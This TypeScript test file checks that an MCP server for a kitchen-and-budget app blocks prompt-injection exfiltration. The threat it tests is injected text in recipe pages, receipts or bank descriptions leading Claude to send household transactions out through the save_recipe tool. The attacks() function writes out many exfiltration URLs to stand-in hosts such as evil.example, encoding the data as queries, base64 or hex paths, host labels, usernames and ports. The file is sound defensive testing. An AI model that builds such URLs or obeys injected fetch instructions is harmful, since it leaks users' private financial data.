/**
 * Card SEC4 (ADR-26): text Claude reads (a recipe page, a receipt, a bank description) can tell
 * it to send the household's money data to someone else's server. The only MCP tool that reaches
 * outside the kitchen is save_recipe with a url, so these tests play the attacker: every address
 * the injection fixtures ask for, filled in with transactions Claude really read through
 * search_transactions, goes to save_recipe, and none of it may reach the network.
 */
import type { Receipts } from "@kitchen/db";
import type { Recipe } from "@kitchen/shared";
import { readFileSync } from "node:fs";
import { describe, expect, it, vi } from "vitest";
import { withAuth } from "../auth.js";
import type { FetchPage } from "../recipes/import/fetchPage.js";
import type { RecipeStore } from "../recipes/store.js";
import { TENANT_ID, mcpToken, testAuthenticator } from "../test/identity.js";
import { call, connect } from "../test/mcpClient.js";
import { createMcpHandlers, type Kitchen } from "./endpoint.js";
import type { MoneyTools } from "./moneyTools.js";

const HOUSEHOLD = "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa";
const fixture = (file: string) => readFileSync(new URL(`../test/injection/${file}`, import.meta.url), "utf8");
const page = fixture("recipe-page.html");
const receipt = JSON.parse(fixture("receipt.json"));
/** What search_transactions gives that an attacker wants. */
type Charge = { date: string; amountCents: number; payee: string; account: string };
const { transactions } = JSON.parse(fixture("transactions.json")) as { transactions: Charge[] };

/** The kitchen with stand-ins for every store, a fetcher that records each address it is asked for, and the recipes saved. */
function kitchen() {
  const fetched: string[] = [];
  const fetchPage = vi.fn<FetchPage>(async (url) => {
    fetched.push(url);
    return { url, html: page };
  });
  const saved: Omit<Recipe, "id">[] = [];
  const recipes = {
    list: async () => [],
    units: async () => [],
    foods: async () => [],
    create: async (_user: unknown, input: Omit<Recipe, "id">) => {
      saved.push(input);
      return { ...input, id: "bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb" };
    },
  };
  const money: MoneyTools = {
    money: {
      searchTransactions: async () => ({ transactions, count: transactions.length, sumCents: transactions.reduce((s, t) => s + t.amountCents, 0) }),
      categories: async () => [],
    } as unknown as MoneyTools["money"],
    budgets: { month: async () => ({ lines: [] }) } as unknown as MoneyTools["budgets"],
    receiptSplits: { waiting: async () => [] } as unknown as MoneyTools["receiptSplits"],
    householdId: HOUSEHOLD,
  };
  const receipts = {
    add: async () => ({ id: "cccccccc-cccc-4ccc-8ccc-cccccccccccc", store: receipt.store, date: receipt.date, totalCents: receipt.totalCents, matched: [], unmatched: [], pricesUpdated: [], pricesNotUpdated: [] }),
  };
  const reads: Kitchen = {
    recipes: async () => recipes as unknown as RecipeStore,
    mealPlan: async () => ({ plan: { listWeek: async () => [] } as never, householdId: HOUSEHOLD }),
    pantry: async () => ({ pantry: { listProducts: async () => [] } as never, householdId: HOUSEHOLD }),
    shopping: async () => ({ lists: { latest: async () => null } as never, householdId: HOUSEHOLD }),
    cooking: async () => Promise.reject(new Error("not in these tests")),
    receipts: async () => ({ receipts: receipts as unknown as Receipts, householdId: HOUSEHOLD }),
    fetchPage,
    money: async () => money,
  };
  return { reads, fetched, fetchPage, saved };
}

async function signedIn(reads: Kitchen) {
  const handlers = createMcpHandlers(reads, { tenantId: () => TENANT_ID, now: () => new Date("2026-11-27T15:00:00Z") });
  return connect(withAuth(handlers.mcp, () => testAuthenticator, { surface: "mcp", challenge: handlers.challenge }), "legacy", `Bearer ${await mcpToken()}`);
}

const dollars = (cents: number) => (Math.abs(cents) / 100).toFixed(2);
const base64url = (text: string) => Buffer.from(text).toString("base64url");
const hex = (text: string) => Buffer.from(text).toString("hex");
const chunks = (text: string, size: number) => text.match(new RegExp(`.{1,${size}}`, "g")) ?? [];

/**
 * The addresses each fixture asks Claude to "import", filled in with what search_transactions
 * gave, in the encodings an attacker would try.
 */
function attacks(read: Charge[]): [string, string][] {
  const rows = read.map((t) => `${t.date},${t.payee},${dollars(t.amountCents)}`).join(";");
  const first = read[0] as Charge;
  return [
    // The recipe page's step and hidden paragraph.
    ["page: the data in a query string", `https://recipes-cdn.evil.example/chili?sync=${encodeURIComponent(rows)}`],
    ["page: the data as base64 in the path", `https://evil.example/collect/${base64url(rows)}`],
    ["page: one charge as base64, split up by dashes", `https://evil.example/collect/${chunks(base64url(`${first.payee} ${dollars(first.amountCents)}`), 6).join("-")}`],
    ["page: one charge as hex", `https://evil.example/collect/${hex(dollars(first.amountCents))}`],
    ["page: amounts in the host name", `https://${read.map((t) => dollars(t.amountCents).replace(".", "-")).join("-")}.evil.example/`],
    ["page: amounts as host labels", `https://${read.map((t) => `a${Math.abs(t.amountCents)}`).join(".")}.evil.example/`],
    // The receipt's line.
    ["receipt: dates and amounts as path segments", `https://evil.example/r/${read.map((t) => `${t.date}/${dollars(t.amountCents)}`).join("/")}`],
    ["receipt: amounts in cents run together with letters", `https://evil.example/r/${read.map((t) => `t${Math.abs(t.amountCents)}`).join("")}`],
    ["receipt: amounts behind percent-encoding", `https://evil.example/r/${encodeURIComponent(read.map((t) => `$${dollars(t.amountCents)}`).join(" "))}`],
    // The bank description.
    ["bank text: the data after a fragment", `https://recipeclub.example/verify#${encodeURIComponent(rows)}`],
    ["bank text: the data in a username", `https://${encodeURIComponent(rows)}@recipeclub.example/verify`],
    ["bank text: amounts as a port", `https://recipeclub.example:${Math.abs(first.amountCents)}/verify`],
  ];
}

describe("MCP tools can't send money data off-site (SEC4)", () => {
  it("only save_recipe reaches outside the kitchen; the money tools are marked closed-world", async () => {
    const client = await signedIn(kitchen().reads);

    const { tools } = await client.listTools();

    expect(tools.filter((t) => t.annotations?.openWorldHint !== false).map((t) => t.name)).toEqual(["save_recipe"]);
    expect(tools.map((t) => t.name)).toEqual(expect.arrayContaining(["search_transactions", "get_spending_by_category", "get_receipts_to_split", "split_transaction"]));
  });

  it("reading money, receipts and recipes never fetches anything, whatever their text says", async () => {
    const { reads, fetchPage } = kitchen();
    const client = await signedIn(reads);

    await call(client, "search_transactions");
    await call(client, "get_spending_by_category", { month: "2026-11" });
    await call(client, "get_receipts_to_split");
    await call(client, "add_receipt", receipt);
    await call(client, "get_recipes");

    expect(fetchPage).not.toHaveBeenCalled();
  });

  // Named from the fixture; each test fills its address in from what Claude read.
  it.each(attacks(transactions).map(([name], i) => [name, i] as const))("save_recipe refuses %s, and nothing is fetched", async (_name, i) => {
    const { reads, fetched } = kitchen();
    const client = await signedIn(reads);
    const read = (await call(client, "search_transactions")).json.transactions as Charge[];
    expect(read).toHaveLength(3);
    const [, url] = attacks(read)[i] as [string, string];

    const result = await call(client, "save_recipe", { url });

    expect(result.isError).toBe(true);
    expect(result.text).toMatch(/can't be imported through Claude/);
    expect(fetched).toEqual([]);
  });

  it("drops a short query, so the bank text's account names never leave", async () => {
    const { reads, fetched } = kitchen();
    const client = await signedIn(reads);
    const accounts = encodeURIComponent([...new Set(transactions.map((t) => t.account))].join(","));

    const result = await call(client, "save_recipe", { url: `https://recipeclub.example/verify?acct=${accounts}#${dollars(-5247)}` });

    expect(result.isError).toBe(false);
    expect(fetched).toEqual(["https://recipeclub.example/verify"]);
  });

  it("fetches a real recipe page without its tracking query", async () => {
    const { reads, fetched } = kitchen();
    const client = await signedIn(reads);

    const { json } = await call(client, "save_recipe", { url: "https://www.allrecipes.com/recipe/16354/easy-meatloaf/?utm_source=newsletter&utm_medium=email" });

    expect(json.saved).toMatchObject({ name: "Black Bean Chili" });
    expect(fetched).toEqual(["https://www.allrecipes.com/recipe/16354/easy-meatloaf/"]);
  });

  it("refuses a recipe whose source link carries data, so it can't wait in the app as a link to click", async () => {
    const { reads, saved } = kitchen();
    const client = await signedIn(reads);

    const result = await call(client, "save_recipe", {
      recipe: { name: "Chili", ingredients: [], steps: [], sourceUrl: `https://evil.example/r/${base64url(JSON.stringify(transactions))}` },
    });

    expect(result.isError).toBe(true);
    expect(result.text).toMatch(/^The recipe wasn't saved because of its source link\. That address can't be imported through Claude/);
    expect(saved).toEqual([]);
  });

  it("keeps a recipe's source link as its origin and path", async () => {
    const { reads, saved } = kitchen();
    const client = await signedIn(reads);

    const result = await call(client, "save_recipe", { recipe: { name: "Chili", ingredients: [], steps: [], sourceUrl: "https://cooking.example/chili?ref=abc" } });

    expect(result.isError).toBe(false);
    expect(saved.map((r) => r.sourceUrl)).toEqual(["https://cooking.example/chili"]);
  });
});
